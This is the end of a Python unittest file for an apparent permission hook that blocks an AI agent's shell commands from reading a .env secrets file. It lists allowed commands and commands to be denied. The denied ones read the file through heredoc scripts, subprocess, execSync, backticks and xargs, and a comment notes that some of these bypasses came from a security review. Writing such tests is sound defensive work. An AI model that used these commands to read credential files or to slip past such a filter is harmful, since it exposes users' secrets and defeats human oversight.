            f"s = s.replace('A', 'SKIP = (\".venv\", \"{DOT_ENV}\")')\nopen(p,'w').write(s)\nEOF",
            f"python3 - <<'EOF'\nfrom pathlib import Path\np = Path('tasks/handoff.md'); t = p.read_text()\n"
            f"p.write_text(t.replace('X', 'count the \"{DOT_ENV}\" refusals'))\nEOF",
            "ls -d ~/.[a-z]* | head -3",                          # a listing, by the listing rule
            # jq's own flags: -C is color and takes no value; --arg takes a name and a value
            f"jq -C '{DOT_ENV}.NAME' config.json", f"jq --arg k v '{DOT_ENV}.NAME' config.json",
            # text with backticks that python writes is text: a backtick runs nothing in python
            f"python3 - <<'EOF'\nfrom pathlib import Path\n"
            f"Path('notes.md').write_text('the `{DOT_ENV}` file and `x` are skipped')\nEOF",
            # a block of text the code writes is text even when it holds code that starts a process
            f"python3 - <<'EOF'\nnew = '''\nGIT = subprocess.run(['git', 'ls-files'])\n"
            f"SKIP = (\".venv\", \"{DOT_ENV}\")\n'''\nopen('src/x.py', 'w').write(new)\nEOF",
        ), "pass")
        self.assert_all((
            f"jq . {DOT_ENV}",                                    # the file after the filter is read
            f"jq -r .KEY config/{DOT_ENV}.local",
            f"python3 - <<'EOF'\nfrom pathlib import Path\nprint(Path('{DOT_ENV}').read_text())\nEOF",
            f"python3 - <<'EOF'\nimport subprocess\nsubprocess.run(['cat', '{DOT_ENV}'])\nEOF",
            f"python3 - <<'EOF'\nimport os\nos.system('cat {DOT_ENV}')\nEOF",
            f"node - <<'EOF'\nconsole.log(require('fs').readFileSync('{DOT_ENV}', 'utf8'))\nEOF",
            f"ls ~/.claude/private/.*",                           # a listing inside a private folder still stops
            "cat .*", "head -n 3 .[a-z]*",                        # a reader with the same glob still stops
            # found by the security review of 2026-12-19
            f"jq -C . {DOT_ENV}",                                 # -C takes no value, so the file is still read
            f"cat <<'EOF' | python3\nprint(open('{DOT_ENV}').read())\nEOF",       # the body goes to python
            f"node - <<'EOF'\nrequire('child_process').execSync(`cat {DOT_ENV}`)\nEOF",
            f"ruby - <<'EOF'\nputs `cat {DOT_ENV}`\nEOF",
            f"python3 - <<'EOF'\nimport subprocess\ncmd = 'cat {DOT_ENV}'\nsubprocess.run(cmd, shell=True)\nEOF",
            f"python3 - <<'EOF'\nimport subprocess\nsubprocess.run(\"\"\"cat {DOT_ENV}\"\"\", shell=True)\nEOF",
            # names printed for another program to read are that program's files
            "printf '%s\\n' .* | xargs cat", "ls .* | xargs cat", "cat $(echo .*)",
            "ls .* | while read f; do cat \"$f\"; done",
        ), "deny")


if __name__ == "__main__":
    unittest.main()
